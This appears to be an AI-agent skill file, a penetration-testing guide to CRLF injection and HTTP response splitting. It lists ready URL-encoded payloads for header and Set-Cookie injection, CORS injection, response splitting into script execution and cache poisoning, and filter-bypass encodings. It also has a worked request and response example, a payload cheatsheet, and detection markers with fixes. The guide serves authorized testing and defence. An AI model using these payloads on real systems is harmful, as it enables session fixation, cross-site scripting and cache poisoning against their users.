---
name: offensive-crlf-injection
description: CRLF injection and HTTP response splitting testing — injecting carriage-return/line-feed sequences into response headers via reflected input (Location, Set-Cookie, redirect targets, custom headers) to add headers, set cookies, split a second response, enable header-based XSS, or poison downstream caches. Covers encodings and filter bypasses (%0d%0a, %0a, %E5%98%8A%E5%98%8D unicode, double-encoding), session fixation via injected Set-Cookie, and open-redirect-to-CRLF escalation. Distinct from request smuggling (that is front-end/back-end desync; this is header injection via input). Use this when user input reaches a response header or redirect URL, when a parameter is echoed into Location, or when log/header values are user-controlled. Trigger terms: CRLF injection, HTTP response splitting, header injection, Location injection, Set-Cookie injection, %0d%0a.
---

# Offensive CRLF Injection / HTTP Response Splitting

HTTP headers are separated by `\r\n` (CRLF). If user input is placed into a response header — a redirect `Location`, a reflected custom header, a `Set-Cookie` value — without stripping CRLF, you can inject your own header lines. A single CRLF lets you add or overwrite headers (set a cookie, inject CORS, break caching); a double CRLF (`\r\n\r\n`) ends the headers and lets you write a whole second response body (classic "response splitting"), enabling header-context XSS and cache poisoning. This is distinct from request smuggling: here you are injecting into a **response** via reflected input, not desyncing a proxy chain.

## Quick Workflow

1. **Find header sinks.** Parameters reflected into `Location` (redirects), `Set-Cookie`, custom `X-*` headers, or any header built from input.
2. **Inject a single CRLF + a test header** and confirm it appears as a real header line in the response.
3. **Escalate**: inject `Set-Cookie` (session fixation), CORS headers, or a double CRLF + body (splitting → XSS/cache poison).
4. **Bypass filters** with alternate encodings when raw CRLF is stripped.
5. **Confirm downstream impact** (cookie set, cache poisoned, script executed).
6. **Record the exact encoded payload**; stripping/encoding CR and LF is the fix and the detection key.

## Confirming Injection

Target a redirect or reflected-header parameter. Inject a benign header after an encoded CRLF:

```
?url=%0d%0aX-Injected:%20true
?redirect=/%0d%0aSet-Cookie:%20test=injected
```

If the raw response grows an `X-Injected: true` or `Set-Cookie: test=injected` **header line** (not body text), CRLF reaches the header block. Inspect the raw bytes — browsers hide header structure.

## Escalation

**Session fixation** — inject a cookie you control:

```
?lang=en%0d%0aSet-Cookie:%20sessionid=attacker_fixed_value
```

**CORS / security-header injection** — add a permissive ACAO or strip protections:

```
?x=1%0d%0aAccess-Control-Allow-Origin:%20https://evil.example%0d%0aAccess-Control-Allow-Credentials:%20true
```

**Response splitting → XSS / cache poisoning** — double CRLF to end headers and write a body the browser renders in the response's own context:

```
?x=1%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
```

A split response that a cache stores poisons it for every visitor (pairs with `offensive-cache-poisoning`).

## Filter Bypasses

When literal `%0d%0a` is filtered, try:

```
%0a            // LF only — many servers accept bare LF as a line terminator
%0d            // CR only
%E5%98%8A%E5%98%8D   // unicode "newline" that some stacks normalize to CR/LF (U+560A/U+560D)
%250d%250a     // double URL-encoding (decoded twice before use)
\r\n / \u000d\u000a  // in JSON/JS contexts
%23%0d%0a      // fragment/encoding tricks per parser
```

Different frameworks normalize differently, so test each; bare `%0a` is the most commonly overlooked.

## Framework-Specific Sinks

The sink is input placed into a response header without stripping CR/LF. Modern frameworks block raw CRLF in header APIs, so the live sinks are usually older stacks, proxies, or redirect builders:

- **PHP:** `header("Location: " . $_GET['url'])` on older PHP; current PHP blocks CRLF in `header()`, so look for custom header writers or pre-7 code.
- **Java:** legacy `response.addHeader`/`setHeader`/`sendRedirect` with user input (older containers before CRLF filtering), or manual header writing in a servlet/filter.
- **Nginx:** `add_header X-Foo $arg_x;` or `return 302 $arg_url;` / `rewrite ... $arg_...` echoing a decoded parameter into a header — a well-known nginx CRLF vector when variables carry decoded `%0d%0a`.
- **Ruby/Python:** older framework versions and hand-built redirect responses; most current releases reject CRLF in header values.
- **Proxies/gateways** that copy an upstream header value built from input.

Because many platforms strip raw CRLF, the **encoding bypasses** (bare `%0a`, unicode-newline, double-encoding) are where real findings live.

## Worked Example

Target: an nginx redirect that reflects the `next` parameter into `Location` via `return 302 $arg_next;`.

Confirm injection with an encoded CRLF plus a test header:

```http
GET /go?next=/home%0d%0aX-Injected:%20true HTTP/1.1
Host: target.example
```
```http
HTTP/1.1 302 Moved Temporarily
Location: /home
X-Injected: true
Content-Length: 0
```

`X-Injected: true` appears as a real header line, not body text — CRLF reached the header block. Escalate to a fixation cookie you control:

```http
GET /go?next=/home%0d%0aSet-Cookie:%20session=attacker_fixed HTTP/1.1
Host: target.example
```
```http
HTTP/1.1 302 Moved Temporarily
Location: /home
Set-Cookie: session=attacker_fixed
```

The injected `Set-Cookie` fixes a session value; if the app later authenticates that session, you have fixation. If raw `%0d%0a` is filtered, retry with bare `%0a` (`next=/home%0aSet-Cookie:...`) or double-encoding (`%250d%250a`). Inspect raw bytes, since browsers hide header structure. Record the encoded payload and the injected response header.

## Detection / Defender View

Encoded CR/LF reaching a header context is a clean, high-signal request/response pattern.

**Request-side markers (attack-payload signal):**
- Parameters (especially redirect/`url`/`next`/`return` and anything header-bound) containing `%0d%0a`, `%0a`, `%0d`, double-encoded `%250d%250a`, or the unicode-newline bytes `%E5%98%8A`/`%E5%98%8D`, followed by a header-looking token (`Set-Cookie:`, `X-`, `Location:`, `Access-Control-`).

**Response-side markers (review-tier, effects only):**
- A response header line whose name/value matches attacker-injected content (an unexpected `Set-Cookie`, `X-Injected`, or injected CORS header that mirrors the request).
- Evidence of a split response (a second status line / duplicated header block / body in header position).

**Defender fix:** strip or reject CR and LF in any value used to build headers or redirect targets, use the framework's safe redirect/cookie APIs (which encode), validate redirect targets against an allowlist, and never reflect raw input into headers.

## Engagement Cheatsheet

| Goal | Payload | Signal |
|---|---|---|
| Confirm | `%0d%0aX-Injected:%20true` | header line appears |
| Fixation | `%0d%0aSet-Cookie:%20sid=attacker` | cookie set |
| CORS inject | `%0d%0aAccess-Control-Allow-Origin:%20https://evil` | ACAO added |
| Split→XSS | `...%0d%0a%0d%0a<script>...` | script in header-context |
| LF-only bypass | `%0aSet-Cookie:...` | when CRLF filtered |
| Double-encode | `%250d%250a` | decoded twice |

## Key References

- OWASP WSTG — Testing for HTTP Splitting/Smuggling; OWASP CRLF Injection.
- Amit Klein, "Divide and Conquer: HTTP Response Splitting, Web Cache Poisoning Attacks, and Related Topics" (original research).
- PortSwigger Web Security Academy — HTTP response/header injection.
- CWE-93 (Improper Neutralization of CRLF Sequences) and CWE-113 (HTTP Response Splitting).

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
